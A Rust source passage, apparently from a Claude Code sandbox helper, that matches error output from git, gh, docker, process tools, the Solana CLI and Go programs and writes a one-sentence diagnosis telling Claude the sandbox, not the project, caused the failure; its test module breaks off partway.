//! What Claude is told after a Bash call that failed in Claude Code's sandbox.
//!
//! A command that can't work there names another cause: `gh` says that nobody is logged in, and Claude
//! believes it. [`sentence`] names the cause, and what the failure doesn't mean. It comes only when the
//! output shows what the sandbox does to that command, also after an exit of 0 (`gh pr list 2>&1 | head`),
//! and for the commands that inside see only what the same command started, when they found nothing.
//!
//! Any command may fail at the sandbox's network ([`network`](super::network)): a host that a client looks up by
//! itself is not found, and on Linux a server on `localhost` that another command started is not there. Then the
//! output alone shows it, after a call that failed or whose pipe hid that. So does the output of any command that
//! the sandbox kept from a path Claude Code protects, from the default wallet, from a Solana RPC host the settings
//! close, or on a Mac from the system's certificate check ([`by_the_output`]).

use std::collections::HashSet;
use std::path::{Path, PathBuf};

use super::line::{self, Os, Place};
use super::{commands, network, solana};
use crate::context::shell;
use crate::firewall::domain;
use crate::gates::exfil;
use crate::policy::tier::Tier;

/// What a command can't reach in the sandbox.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Kind {
    /// A login: a key, the keychain, a token it has to renew.
    Login,
    /// The socket of the Docker daemon.
    Daemon,
    /// The repository's settings: `.git/config`, `.git/hooks`, `.gitmodules`.
    Settings,
    /// Other processes, to look at.
    Processes,
    /// Other processes, to stop.
    Signals,
    /// The key that signs a commit.
    Signing,
    /// Solana's `install` folder, where `anchor` switches the version a project needs.
    Toolchain,
    /// A Solana RPC host that the Solana data closes inside.
    Cluster,
    /// The files Claude Code protects in the project (`.claude/settings.json`, `.mcp.json` and the like),
    /// which git can't replace inside when it changes branches or applies changes.
    Protected,
    /// Something else outside.
    Other,
    /// On Linux, a server on `localhost` that another command started, or one outside: each command has a
    /// `localhost` of its own there.
    Localhost,
    /// A host that a client looks up by itself, as database clients do: the network goes out only through the
    /// sandbox's proxy, which such a client doesn't use.
    Lookup,
}

/// What any program prints that the sandbox has stopped, in lowercase. It counts only where the commands that can't
/// work inside may have printed it alone ([`line::alone`]).
const ANY: &[&str] = &["operation not permitted", "read-only file system"];

/// What a server prints that answered a request: the login went through.
const SERVED: &str = "the requested url returned error";

/// What `kill` prints for a process that is not there, inside or out.
const NO_SUCH_PROCESS: &str = "no such process";

/// What decides whether a sign counts, besides the output.
#[derive(Debug, Clone, Copy)]
struct Reading<'a> {
    /// The call ended with another status than 0.
    failed: bool,
    /// The commands that can't work inside are all that may have failed or printed a sign of [`ANY`].
    alone: bool,
    /// The command is git, which goes out through the sandbox's proxy: the proxy looks its hosts up, so one that
    /// is not found is not there.
    git: bool,
    /// The hosts that the settings close (`sandbox.network.deniedDomains`).
    closed: &'a [String],
}

impl Kind {
    /// What a command of this kind prints when the sandbox has stopped it, besides [`ANY`].
    fn signs(self) -> &'static [&'static str] {
        match self {
            Kind::Login => &[
                "auth login",
                "token in keyring",
                "x509: ",
                "permission denied (publickey",
                "could not read from remote repository",
                "correct access rights",
                "could not read username",
                "could not resolve host",
                "unable to access",
                "unable to locate credentials",
            ],
            Kind::Daemon => &["the docker daemon"],
            Kind::Settings => &["could not lock config", "could not write config"],
            Kind::Processes => &["cannot get process list"],
            Kind::Signals => &[],
            Kind::Signing => &["failed to sign", "failed to write commit object"],
            Kind::Toolchain => solana::STOPPED,
            Kind::Cluster => &[],
            // git goes on, and may end with 0.
            Kind::Protected => &[UNLINKED],
            Kind::Other => &["browsertype.launch", "x509: ", "could not resolve host"],
            // What they print says where it connected ([`network`]).
            Kind::Localhost | Kind::Lookup => &[],
        }
    }

    /// What, on the line of a sign, shows another cause: a server that answered; for git a host that was not
    /// found, as the proxy did not find it either; a browser that is not installed.
    fn voids(self, git: bool) -> &'static [&'static str] {
        match self {
            Kind::Login if git => &[SERVED, "could not resolve host"],
            Kind::Login => &[SERVED],
            Kind::Other => &["executable doesn't exist"],
            _ => &[],
        }
    }

    /// Whether `output` (in lowercase) shows that the sandbox has stopped a command of this kind.
    fn shown(self, output: &str, reading: &Reading) -> bool {
        let Reading {
            failed,
            alone,
            git,
            closed,
        } = *reading;
        // A failure of the line is this command's only where nothing else may have failed. `kill` fails for a
        // process that is not there, too.
        let quiet = match self {
            Kind::Processes => (failed && alone) || output.trim().is_empty(),
            Kind::Signals => failed && alone && !output.contains(NO_SUCH_PROCESS),
            _ => false,
        };
        // A hook of the repository may have stopped the commit, and a build that doesn't switch anything.
        let any = match self {
            Kind::Signing | Kind::Toolchain | Kind::Protected | Kind::Localhost | Kind::Lookup => {
                &[][..]
            }
            _ if alone => ANY,
            _ => &[],
        };
        let after_failure = match self {
            Kind::Toolchain if failed => solana::WENT_ON,
            _ => &[],
        };
        let signs: Vec<&str> = any
            .iter()
            .chain(self.signs())
            .chain(after_failure)
            .copied()
            .collect();
        let voids = self.voids(git);
        let signed = output.lines().any(|line| {
            signs.iter().any(|sign| line.contains(sign))
                && !voids.iter().any(|void| line.contains(void))
        });
        let closed = self == Kind::Cluster && solana::names_a_closed_host(output, closed);
        let network = match self {
            Kind::Localhost => network::refused_here(output),
            Kind::Lookup => network::not_found(output),
            _ => false,
        };
        // git's own words, after a command that runs, too.
        let worktree = self == Kind::Settings && no_worktree(output);
        quiet || closed || network || signed || worktree
    }
}

/// What a program prints where the sandbox kept it from writing a path, in lowercase: the words of macOS, and on Linux
/// and WSL2 those of a read-only mount and of one in the place of a name (Claude Code's troubleshooting page).
const UNWRITTEN: &[&str] = &[
    "operation not permitted",
    "read-only file system",
    "device or resource busy",
];

/// What git prints where it could not make the folder of a new worktree in `.git/worktrees`, which Claude Code
/// protects, or the worktree's own outside the folders the sandbox opens. It has made the branch of `-b` by then.
const NO_WORKTREE: &[&str] = &[
    "could not create leading directories of '",
    "could not create directory of '",
];

/// Whether `output` (in lowercase) has git saying that the sandbox kept it from making a worktree's folder.
fn no_worktree(output: &str) -> bool {
    output.lines().any(|line| {
        NO_WORKTREE.iter().any(|sign| line.contains(sign))
            && UNWRITTEN.iter().any(|sign| line.contains(sign))
    })
}

/// The branch that `-b` has `git worktree add` make in `command`, as the line spells it.
fn new_branch(command: &str) -> Option<String> {
    let parsed = shell::parse(command);
    parsed.commands.iter().find_map(|cmd| {
        if commands::plain_program(cmd)? != "git" {
            return None;
        }
        let words: Vec<&str> = cmd.words.iter().map(|w| w.text.as_str()).collect();
        let at = words
            .windows(2)
            .position(|pair| pair == ["worktree", "add"])?;
        let mut rest = words[at + 2..].iter();
        while let Some(&word) = rest.next() {
            if word == "--" {
                return None;
            }
            match word.strip_prefix("-b") {
                Some("") => return rest.next().map(|branch| branch.to_string()),
                Some(branch) if !branch.starts_with('-') => return Some(branch.to_string()),
                _ => {}
            }
        }
        None
    })
}

/// What git prints, in lowercase, where the sandbox kept a clone from writing: the folder of the clone, outside those
/// the sandbox opens, and on a Mac a sample hook for the new repository's `.git/hooks`, which Claude Code protects in
/// any folder.
const NO_WORK_TREE: &str = "could not create work tree dir '";
const NO_COPY: &str = "cannot copy '";

/// Where git puts the sample hooks of a new repository, under its folder.
const HOOKS: &str = "/.git/hooks/";

/// What Claude is told about a `git clone` that the sandbox kept from writing its folder, `{dir}`.
const CLONE: &str =
    "Sandbox blocked `git clone` from writing `{dir}`; not a file permission problem, it works \
                     outside the sandbox.";

/// The folder of a clone that git says the sandbox kept it from writing (`original`, and in lowercase `text`): the one
/// it could not make, or the one whose `.git/hooks` it could not fill. A folder under the session's, `cwd`, from there.
fn unwritten_clone(original: &str, text: &str, cwd: &Path) -> Option<String> {
    let dir = original
        .lines()
        .zip(text.lines())
        .find_map(|(line, lower)| {
            if !UNWRITTEN.iter().any(|sign| lower.contains(sign)) {
                return None;
            }
            let quoted = |at: usize| {
                let rest = &line[at..];
                rest.find('\'').map(|end| &rest[..end])
            };
            if let Some(at) = lower.find(NO_WORK_TREE) {
                return quoted(at + NO_WORK_TREE.len());
            }
            // `cannot copy '<sample>' to '<folder>/.git/hooks/<sample>'`
            let at = lower.find(NO_COPY)?;
            let to = at + lower[at..].find("' to '")? + "' to '".len();
            let path = quoted(to)?;
            path.find(HOOKS).map(|end| &path[..end])
        });
    let dir = dir.filter(|dir| !dir.is_empty())?;
    let under = Path::new(dir).strip_prefix(cwd).ok();
    let under = under.filter(|rest| cwd.parent().is_some() && !rest.as_os_str().is_empty());
    Some(under.map_or_else(|| dir.to_string(), |rest| rest.display().to_string()))
}

/// Whether `command` runs `git clone`.
fn clones(command: &str) -> bool {
    let parsed = shell::parse(command);
    let mut gits = parsed.commands.iter().filter_map(line::git_words);
    gits.any(|words| words.first() == Some(&"clone"))
}

/// Whether the command that a list names `name` is git.
fn is_git(name: &str) -> bool {
    name == "git" || name.starts_with("git ")
}

/// What a call has given back.
#[derive(Debug, Clone, Copy)]
pub struct Output<'a> {
    /// What it printed, both streams.
    pub text: &'a str,
    /// It ended with another status than 0.
    pub failed: bool,
}

/// Whether `output` may hold what [`sentence`] looks for, before anything is read: a sign, or nothing at all.
pub fn may_show(output: &Output) -> bool {
    let text = output.text.to_ascii_lowercase();
    // As much as any line may show: every host the Solana data closes, at High.
    let closed =
        crate::firewall::domain::builtin().deny_domains_at(crate::policy::tier::Tier::High);
    let closed: Vec<String> = closed.into_iter().map(str::to_string).collect();
    let reading = Reading {
        failed: output.failed,
        alone: true,
        git: false,
        closed: &closed,
    };
    let kinds = [
        Kind::Login,
        Kind::Daemon,
        Kind::Settings,
        Kind::Processes,
        Kind::Signals,
        Kind::Signing,
        Kind::Toolchain,
        Kind::Cluster,
        Kind::Protected,
        Kind::Other,
        Kind::Localhost,
        Kind::Lookup,
    ];
    // What the output alone tells ([`by_the_output`]).
    let mut signs = UNWRITTEN.iter().chain(TUNNEL_REFUSED);
    let told = signs.any(|sign| text.contains(sign))
        || [NO_SIGNER, UNREACHED, NO_TRUST]
            .iter()
            .any(|sign| text.contains(sign));
    told || kinds.iter().any(|kind| kind.shown(&text, &reading))
}

/// What Claude is told about a call of `command` that ran inside the sandbox and gave back `output`: one
/// sentence about the commands that failed because they can't work there, or else about the network there.
pub fn sentence(command: &str, output: &Output, place: &Place) -> Option<String> {
    let text = output.text.to_ascii_lowercase();
    let shown = line::cannot_work(command, place);
    let reading = Reading {
        failed: output.failed,
        alone: !shown.is_empty() && line::alone(command, place),
        git: false,
        closed: &place.settings.denied_hosts,
    };
    // git's own words for the folder of a clone, on any line: no login.
    let clone = unwritten_clone(output.text, &text, &place.cwd).filter(|_| clones(command));
    let mut shown = shown.into_iter().filter(|(name, kind)| {
        let git = is_git(name);
        let cloned = *kind == Kind::Login && git && clone.is_some();
        cloned || kind.shown(&text, &Reading { git, ..reading })
    });
    let Some((first, kind)) = shown.next() else {
        return by_the_output(command, output, &text, place)
            .or_else(|| on_the_network(command, output, &text, place));
    };
    let mut names = vec![format!("`{first}`")];
    names.extend(
        shown
            .filter(|(_, k)| *k == kind)
            .map(|(n, _)| format!("`{n}`")),
    );
    let files = match kind {
        Kind::Protected => unlinked(output.text),
        _ => Vec::new(),
    };
    let mut told = said(kind, &names, &files);
    if let Some(dir) = clone.filter(|_| kind == Kind::Login) {
        told = CLONE.replace("{dir}", &dir);
    }
    // A second try with the same `-b` fails outside too.
    let worktree = kind == Kind::Settings && names.iter().any(|n| n == "`git worktree add`");
    if let Some(branch) = new_branch(command).filter(|_| worktree && no_worktree(&text)) {
        told.push_str(&format!(
            " It made branch `{branch}` before it failed, so run it without `-b`: `git worktree add <path> \
             {branch}`."
        ));
    }
    Some(told)
}

/// What only reads, and writes a file only by a redirect: what it prints may be an old failure (`cat build.log`).
const READS: &[&str] = &[
    "[",
    "bat",
    "batcat",
    "cat",
    "cd",
    "column",
    "cut",
    "diff",
    "echo",
    "egrep",
    "false",
    "fgrep",
    "grep",
    "head",
    "jq",
    "journalctl",
    "less",
    "ls",
    "more",
    "nl",
    "printf",
    "pwd",
    "rg",
    "sleep",
    "tac",
    "tail",
    "test",
    "tr",
    "true",
    "uniq",
    "wc",
    "zcat",
    "zgrep",
];

/// The names that Claude Code's sandbox keeps commands from writing wherever they are in the folders it opens: its
/// runtime's (0.0.83) files and folders.
const PROTECTED: &[&str] = &[
    ".bash_profile",
    ".bashrc",
    ".gitconfig",
    ".gitmodules",
    ".idea",
    ".mcp.json",
    ".profile",
    ".ripgreprc",
    ".vscode",
    ".zprofile",
    ".zshrc",
];

/// The names in `.claude` that Claude Code (2.1.330) protects as well, its settings among them.
const PROTECTED_IN_CLAUDE: &[&str] = &[
    "agents",
    "commands",
    "hooks",
    "launch.json",
    "loop.md",
    "output-styles",
    "routines",
    "scheduled_tasks.json",
    "settings.json",
    "settings.local.json",
    "skills",
    "workflows",
];

/// What the Solana CLI prints where it found no default signer, in lowercase, before the keypair it looked for: `No
/// default signer found, run "solana-keygen new -o <path>" to create a new one`.
const NO_SIGNER: &str = "no default signer found, run \"solana-keygen new -o ";

/// What a client prints where the sandbox's proxy refused to open a tunnel to a host, in lowercase: curl's, Node's
/// `fetch` and Python's, and the proxy's own words for a host the settings close, which Node's `https` and Python
/// pass on.
const TUNNEL_REFUSED: &[&str] = &[
    "connect tunnel failed, response 403",
    "proxy response (403)",
    "tunnel connection failed: 403",
    "host is on the deny list",
];

/// What the Solana CLI and other clients in Rust (reqwest) print before the URL of a host they couldn't reach.
const UNREACHED: &str = "error sending request for url (";

/// What a program written in Go prints on a Mac where it could not reach the system's trust service, which the sandbox
/// closes unless `sandbox.enableWeakerNetworkIsolation` opens it, as Relaxed's block does.
const NO_TRUST: &str = "x509: osstatus -26276";

/// The sentence that the output alone tells, where no command of the line that can't work inside names the failure:
/// a path Claude Code protects, a wallet the sandbox closes, a Solana RPC host the settings close, on a Mac a
/// certificate that a program written in Go could not check. Only where the call failed or a pipe may hide that, and
/// a command of the line may have done it: one that writes, or that doesn't only print what is there.
fn by_the_output(command: &str, output: &Output, text: &str, place: &Place) -> Option<String> {
    let writes = protected_writes(output.text, text);
    let trust = place.os == Os::Mac && text.contains(NO_TRUST);
    let signed = text.contains(NO_SIGNER);
    let refused = text.contains(UNREACHED) || TUNNEL_REFUSED.iter().any(|sign| text.contains(sign));
    if writes.is_empty() && !trust && !signed && !refused {
        return None;
    }
    let line = line::inside(command, place)?;
    if !(output.failed || line.piped) {
        return None;
    }
    if !writes.is_empty() && may_write(command) {
        let shown: Vec<String> = writes.iter().map(|path| format!("`{path}`")).collect();
        let what = match shown.len() {
            1 => format!("{}, a path", shown[0]),
            _ => format!("{}, paths", listed(&shown, 3)),
        };
        return Some(format!(
            "Sandbox blocked changing {what} Claude Code protects; not a file permission problem. The command has \
             to run outside the sandbox, with the user's approval."
        ));
    }
    if !line.connects {
        return None;
    }
    if let Some(wallet) = closed_wallet(output.text, text, place) {
        return Some(format!(
            "Sandbox keeps the wallet `{wallet}` from being read, so the command found no default signer; the \
             wallet is there, don't create a new one. It works outside the sandbox."
        ));
    }
    let hosts = closed_rpc_hosts(command, text, place);
    if !hosts.is_empty() {
        let shown: Vec<String> = hosts.iter().map(|host| format!("`{host}`")).collect();
        let (what, works) = match shown.len() {
            1 => (
                format!("request to {}, a Solana RPC host", shown[0]),
                "it works",
            ),
            _ => (
                format!("requests to {}, Solana RPC hosts", listed(&shown, 3)),
                "they work",
            ),
        };
        return Some(format!(
            "Sandbox blocked the {what} the settings close inside; not a network problem, {works} outside the \
             sandbox."
        ));
    }
    trust.then(|| GO.to_string())
}

/// What Claude is told about a program written in Go that could not check a certificate on a Mac.
const GO: &str = "Sandbox on a Mac keeps programs written in Go from checking certificates; not a network problem, \
                  the command works outside the sandbox.";

/// Whether a command of `command` may have written a file: one that doesn't only read ([`READS`]), or a redirect
/// into a file.
fn may_write(command: &str) -> bool {
    shell::parse(command).commands.iter().any(|cmd| {
        let logs = cmd.words.iter().take(3).any(|w| w.text == "logs");
        let reads = logs || commands::plain_program(cmd).is_some_and(|p| READS.contains(&p));
        cmd.writes_file || !reads
    })
}

/// The paths Claude Code protects that the output (`original`, and in lowercase `text`) says a program could not
/// write, each once, as it names them: on a line with what the sandbox makes it print ([`UNWRITTEN`]), quoted, else
/// as a word of its own. Not where git names them: [`Kind::Protected`] tells that.
fn protected_writes(original: &str, text: &str) -> Vec<String> {
    let mut seen: HashSet<&str> = HashSet::new();
    let mut paths: Vec<String> = Vec::new();
    for (line, lower) in original.lines().zip(text.lines()) {
        if !UNWRITTEN.iter().any(|sign| lower.contains(sign)) || lower.contains(UNLINKED) {
            continue;
        }
        let quoted = line
            .split(['\'', '"'])
            .skip(1)
            .step_by(2)
            .filter(|p| protected(p));
        let quoted: Vec<&str> = quoted.collect();
        let words = line
            .split(|c: char| c.is_whitespace() || matches!(c, '\'' | '"' | '`'))
            .map(|word| word.trim_end_matches([':', ',', ';', ')', ']', '>']))
            .filter(|word| protected(word));
        let named = match quoted.is_empty() {
            true => words.collect(),
            false => quoted,
        };
        for path in named {
            if seen.insert(path) {
                paths.push(path.to_string());
            }
        }
    }
    paths
}

/// Whether `path` is or lies in a name that Claude Code protects ([`PROTECTED`], [`PROTECTED_IN_CLAUDE`]), in any
/// case, as macOS takes `.Claude/Settings.json` for the same file.
fn protected(path: &str) -> bool {
    let parts: Vec<&str> = path
        .split('/')
        .filter(|part| !part.is_empty() && *part != ".")
        .collect();
    let is = |names: &[&str], part: &str| names.iter().any(|name| name.eq_ignore_ascii_case(part));
    parts.iter().enumerate().any(|(at, part)| {
        let in_claude = part.eq_ignore_ascii_case(".claude")
            && parts
                .get(at + 1)
                .is_some_and(|next| is(PROTECTED_IN_CLAUDE, next));
        is(PROTECTED, part) || in_claude
    })
}

/// The keypair that the Solana CLI says it found no default signer in (`original`, and in lowercase `text`), where it
/// is there and the settings close it to commands inside (`sandbox.filesystem.denyRead`, as the plugin's block does
/// with the default wallet at every tier): the same call works outside.
fn closed_wallet(original: &str, text: &str, place: &Place) -> Option<String> {
    let at = text.find(NO_SIGNER)? + NO_SIGNER.len();
    let rest = &original[at..];
    let path = &rest[..rest.find('"')?];
    let home = (place.env)("HOME")
        .filter(|home| !home.is_empty())
        .map(PathBuf::from)
        .or_else(|| place.home.clone());
    let mut closed = place.settings.closed.iter();
    let closed = closed.any(|entry| closes(entry, Path::new(path), home.as_deref()));
    (closed && Path::new(path).is_file()).then(|| path.to_string())
}

/// Whether the `denyRead` entry `entry` closes `path`: it names the path or a folder above it, also as a pattern, with
/// `~` for the home folder.
fn closes(entry: &str, path: &Path, home: Option<&Path>) -> bool {
    let entry = match entry.strip_prefix('~') {
        Some(rest) if rest.is_empty() || rest.starts_with('/') => match home {
            Some(home) => format!("{}{rest}", home.display()),
            None => return false,
        },
        _ => entry.to_string(),
    };
    let entry = entry.trim_end_matches('/');
    let pattern = glob::Pattern::new(entry).ok();
    let options = glob::MatchOptions {
        require_literal_separator: true,
        ..glob::MatchOptions::default()
    };
    path.ancestors().any(|at| {
        let at = at.to_string_lossy();
        at == entry
            || pattern
                .as_ref()
                .is_some_and(|pattern| pattern.matches_with(&at, options))
    })
}

/// The Solana RPC hosts, as the Solana data closes them at some tier, that the settings close and the call names
/// (`command`, and in lowercase its output `text`) where the sandbox's proxy refused one: each once, as they come.
/// Not a host that only the settings close: that one is closed for another reason than mainnet.
fn closed_rpc_hosts(command: &str, text: &str, place: &Place) -> Vec<String> {
    let closed = &place.settings.denied_hosts;
    let rpc = domain::builtin().deny_domains_at(Tier::High);
    let fits = |host: &str| {
        closed
            .iter()
            .any(|pattern| exfil::host_matches(host, pattern))
            && rpc.iter().any(|pattern| exfil::host_matches(host, pattern))
    };
    // reqwest names the URL it could not reach.
    let unreached = text.match_indices(UNREACHED).filter_map(|(at, _)| {
        let url = &text[at + UNREACHED.len()..];
        let rest = url.split_once("://").map_or(url, |(_, rest)| rest);
        rest.split(['/', ':', ')', '?']).next()
    });
    let command = command.to_ascii_lowercase();
    let named: Vec<&str> = match TUNNEL_REFUSED.iter().any(|sign| text.contains(sign)) {
        true => host_words(&command).chain(host_words(text)).collect(),
        false => Vec::new(),
    };
    let mut hosts: Vec<String> = Vec::new();
    for host in unreached.chain(named) {
        if fits(host) && !hosts.iter().any(|known| known == host) {
            hosts.push(host.to_string());
        }
    }
    hosts
}

/// The words of `text` that may be names of hosts: letters, digits, dots and dashes, with a dot inside.
fn host_words(text: &str) -> impl Iterator<Item = &str> {
    text.split(|c: char| !(c.is_ascii_alphanumeric() || c == '.' || c == '-'))
        .map(|word| word.trim_matches(['.', '-']))
        .filter(|word| word.contains('.'))
}

/// The sentence about a client that the network of the sandbox stopped, where no command of the line names the
/// failure. A host it didn't find comes first: a server on `localhost` may have stopped for that. Only when the
/// call failed or a pipe may hide that, and a command may have connected; for `localhost`, only on Linux, and
/// where the line starts no server of its own, whose `localhost` it would share.
fn on_the_network(command: &str, output: &Output, text: &str, place: &Place) -> Option<String> {
    let linux = place.os == Os::Linux;
    let possible = |kind: Kind| kind != Kind::Localhost || linux;
    let reading = Reading {
        failed: output.failed,
        alone: false,
        git: false,
        closed: &place.settings.denied_hosts,
    };
    let shown = [Kind::Lookup, Kind::Localhost]
        .map(|kind| (kind, possible(kind) && kind.shown(text, &reading)));
    if !shown.iter().any(|(_, shown)| *shown) {
        return None;
    }
    let line = line::inside(command, place)?;
    if !(output.failed || line.piped) || !line.connects {
        return None;
    }
    let fits = |kind: Kind| kind != Kind::Localhost || !line.serves;
    let (kind, _) = shown
        .into_iter()
        .find(|(kind, shown)| *shown && fits(*kind))?;
    Some(said(kind, &[], &[]))
}

/// What git prints for a file it could not replace: `error: unable to unlink old '<file>': …`.
const UNLINKED: &str = "unable to unlink old '";

/// The files git says it could not replace, each once, as it names them. A name seen before is found in a set, so
/// the time grows with the output, not with its square.
fn unlinked(text: &str) -> Vec<String> {
    let mut seen: HashSet<&str> = HashSet::new();
    let mut files: Vec<String> = Vec::new();
    for (at, _) in text.match_indices(UNLINKED) {
        let rest = &text[at + UNLINKED.len()..];
        let Some(end) = rest.find('\'') else {
            break;
        };
        let file = &rest[..end];
        if !file.is_empty() && seen.insert(file) {
            files.push(file.to_string());
        }
    }
    files
}

/// `items` as a list in a sentence: the first `most` of them, then how many more.
fn listed(items: &[String], most: usize) -> String {
    let more = items.len().saturating_sub(most);
    let shown = &items[..items.len().min(most)];
    match (shown.split_last(), more) {
        (Some((last, [])), 0) => last.clone(),
        (Some((last, others)), 0) => format!("{} and {last}", others.join(", ")),
        (Some(_), more) => format!("{} and {more} more", shown.join(", ")),
        (None, _) => String::new(),
    }
}

/// The sentence about `names` of `kind`: that the sandbox caused it, what it doesn't mean, and that it works outside.
/// Short, and no order: Claude decides what to do with it. `files` are those git could not replace, which can run
/// code: running the command outside is left to the user, as Claude Code's own warning has it.
fn said(kind: Kind, names: &[String], files: &[String]) -> String {
    let list = listed(names, usize::MAX);
    let (them, works) = match names.len() {
        1 => ("it", "works"),
        _ => ("they", "work"),
    };
    let after = format!("{them} {works} outside the sandbox.");
    match kind {
        Kind::Login => format!("Sandbox blocked the login for {list}; not a login problem, {after}"),
        Kind::Daemon => {
            format!("Sandbox blocked the Docker daemon for {list}; Docker may be running, {after}")
        }
        Kind::Settings => format!(
            "Sandbox blocked {list} from the repository's settings; the repository is fine, {after}"
        ),
        Kind::Processes => format!(
            "Sandbox shows {list} only this command's own processes; others may be running, {after}"
        ),
        Kind::Signals => format!(
            "Sandbox lets {list} reach only this command's own processes; others were not reached, {after}"
        ),
        Kind::Signing => format!(
            "Sandbox blocked the signing key; not a key problem, {list} {works} outside the sandbox."
        ),
        Kind::Toolchain => format!(
            "Sandbox blocked {list} from switching the Solana version; the project is fine, {after}"
        ),
        Kind::Cluster => format!(
            "Sandbox blocked {list} from the cluster's RPC host; not a network problem, {after}"
        ),
        Kind::Protected => {
            let shown: Vec<String> = files.iter().map(|f| format!("`{f}`")).collect();
            let (what, held) = match shown.len() {
                0 => ("files Claude Code protects".to_string(), "they still hold"),
                1 => (format!("{}, a file Claude Code protects", shown[0]), "it still holds"),
                _ => (format!("{}, files Claude Code protects", listed(&shown, 3)), "they still hold"),
            };
            format!(
                "Sandbox blocked {list} from replacing {what}; {held} what was there before, which \
                 `git commit -a` would take along. Claude Code protects these files since they can \
                 run code, so running {list} outside the sandbox is the user's call."
            )
        }
        Kind::Other => format!("Sandbox blocked {list}; not a project problem, {after}"),
        Kind::Localhost => LOCALHOST.to_string(),
        Kind::Lookup => LOOKUP.to_string(),
    }
}

/// What Claude is told about a server on `localhost` that a command on Linux didn't reach.
const LOCALHOST: &str = "Sandbox on Linux gives each command its own localhost; the server may be running, \
                         in another command or outside. Start the server and what talks to it in one \
                         command, or run both outside the sandbox.";

/// What Claude is told about a host that a client didn't find by itself.
const LOOKUP: &str =
    "Sandbox lets the network out only through its proxy, which this client doesn't use, so it finds no \
     host, even an allowed one; the host may be up, it works outside the sandbox.";

#[cfg(all(test, unix))]
mod tests {
    use super::super::line::Os;
    use super::*;

    fn place(excluded: &[&str]) -> Place {
        let mut place = Place {
            os: Os::Mac,
            home: Some("/home/u".into()),
            settings: Default::default(),
            env: |_| None,
            cwd: "/".into(),
        };
        place.settings.excluded = excluded.iter().map(|e| e.to_string()).collect();
        place
    }

    fn failed(text: &str) -> Output<'_> {
        Output { text, failed: true }
    }

    fn worked(text: &str) -> Output<'_> {
        Output {
            text,
            failed: false,
        }
    }

    const GH: &str =
        "Sandbox blocked the login for `gh`; not a login problem, it works outside the sandbox.";

    #[test]
    fn the_sentence_names_the_cause_and_what_it_does_not_mean() {
        let token =
            "X Failed to log in to github.com account example (default)\n  - The token in default \
                     is invalid.\n  - To re-authenticate, run: gh auth login -h github.com";
        let caused = GH.to_string();
        let pushed =
            "\nPlease make sure you have the correct access rights\nand the repository exists.";
        let tail = sentence("git push 2>&1 | tail -3", &worked(pushed), &place(&[]));
        let denied = failed("Permission denied (publickey).");
        assert!(tail.is_some());
        assert_eq!(tail, sentence("git push", &denied, &place(&[])));
        for (line, output) in [
            ("gh auth status", failed(token)),
            (
                "gh pr checks 1 2>&1 | head",
                worked("tls: failed to verify certificate: x509: OSStatus -26276"),
            ),
            (
                "cd app && gh pr list",
                failed("HTTP 401 ~ Try authenticating with:  gh auth login"),
            ),
        ] {
            assert_eq!(
                sentence(line, &output, &place(&[])),
                Some(caused.clone()),
                "{line}"
            );
        }
        for (line, output, said) in [
            (
                "npm test && git push && git push --tags",
                failed("git@github.com: Permission denied (publickey).\nfatal: Could not read from remote repository."),
                "Sandbox blocked the login for `git push`; not a login problem, it works outside the sandbox.",
            ),
            (
                "git push 2>&1 | tail -3 && gh pr create --fill",
                worked("fatal: could not read Username for 'https://github.com': Device not configured"),
                "Sandbox blocked the login for `git push` and `gh`; not a login problem, they work outside the \
                 sandbox.",
            ),
            (
                "cd app && docker ps | head",
                worked("Cannot connect to the Docker daemon at unix:///Users/u/.docker/run/docker.sock. Is the docker daemon running?"),
                "Sandbox blocked the Docker daemon for `docker`; Docker may be running, it works outside the \
                 sandbox.",
            ),
            (
                "git remote add upstream https://x/y.git",
                failed("error: could not lock config file .git/config: Operation not permitted"),
                "Sandbox blocked `git remote` from the repository's settings; the repository is fine, it works \
                 outside the sandbox.",
            ),
            (
                "lsof -ti:3000 | head",
                worked(""),
                "Sandbox shows `lsof` only this command's own processes; others may be running, it works \
                 outside the sandbox.",
            ),
            (
                "pgrep -f vite; ps aux | grep vite",
                failed("pgrep: Cannot get process list"),
                "Sandbox shows `pgrep` and `ps` only this command's own processes; others may be running, they \
                 work outside the sandbox.",
            ),
            (
                "git add a && git commit -m x && git push",
                failed("error: gpg failed to sign the data\nfatal: failed to write commit object"),
                "Sandbox blocked the signing key; not a key problem, `git commit` works outside the sandbox.",
            ),
            (
                "cd app && npx playwright test",
                failed("browserType.launch: Target page, context or browser has been closed"),
                "Sandbox blocked `npx playwright`; not a project problem, it works outside the sandbox.",
            ),
        ] {
            assert_eq!(sentence(line, &output, &place(&[])).as_deref(), Some(said), "{line}");
        }
    }

    #[test]
    fn a_failure_with_another_cause_gets_none() {
        let place = place(&[]);
        for (line, output) in [
            (
                "git push",
                failed(
                    "! [rejected] main -> main (non-fast-forward)\nerror: failed to push some refs",
                ),
            ),
            (
                "npm test && git push",
                failed("test result: FAILED. 1 passed; 1 failed"),
            ),
            (
                "gh pr chekcs 1",
                failed("unknown command \"chekcs\" for \"gh pr\""),
            ),
            (
                "git merge feature",
                failed("CONFLICT (content): Merge conflict in a.rs"),
            ),
            (
                "docker ps | head",
                worked("CONTAINER ID   IMAGE   NAMES\n4f1c2d3e4a5b   postgres:17   shop-db"),
            ),
            (
                "lsof -i :3000",
                worked("node    123 u   23u  IPv4  TCP *:3000 (LISTEN)"),
            ),
            ("npm run dev & sleep 5; kill %1", worked("")),
            (
                "npm install",
                failed("npm ERR! EACCES: Operation not permitted, open '/usr/lib/x'"),
            ),
            (
                "git status && git log",
                failed("fatal: Operation not permitted"),
            ),
            (
                "git commit -m x",
                failed("husky: .git/hooks: Operation not permitted"),
            ),
        ] {
            assert_eq!(sentence(line, &output, &place), None, "{line}");
        }
    }

    /// The sandbox caused none of these, so Claude is told nothing, and goes on to the real cause.
    #[test]
    fn a_failure_the_sandbox_did_not_cause_is_not_blamed_on_it() {
        let place = place(&[]);
        let mut blamed = Vec::new();
        for (line, output) in [
            // `git push` never ran: `npm test` failed first.
            (
                "npm test && git push",
                failed("npm ERR! Error: EPERM: operation not permitted, open '/p/node_modules/.cache/x'"),
            ),
            // The server answered, so the login went through.
            (
                "git push origin main",
                failed(
                    "remote: Permission to acme/app.git denied to someone.\nfatal: unable to access \
                     'https://github.com/acme/app.git/': The requested URL returned error: 403",
                ),
            ),
            // git goes through the sandbox's proxy, which finds the hosts: this one is not there.
            (
                "cd /tmp && git clone https://githb.com/acme/app.git",
                failed(
                    "Cloning into 'app'...\nfatal: unable to access 'https://githb.com/acme/app.git/': \
                     Could not resolve host: githb.com",
                ),
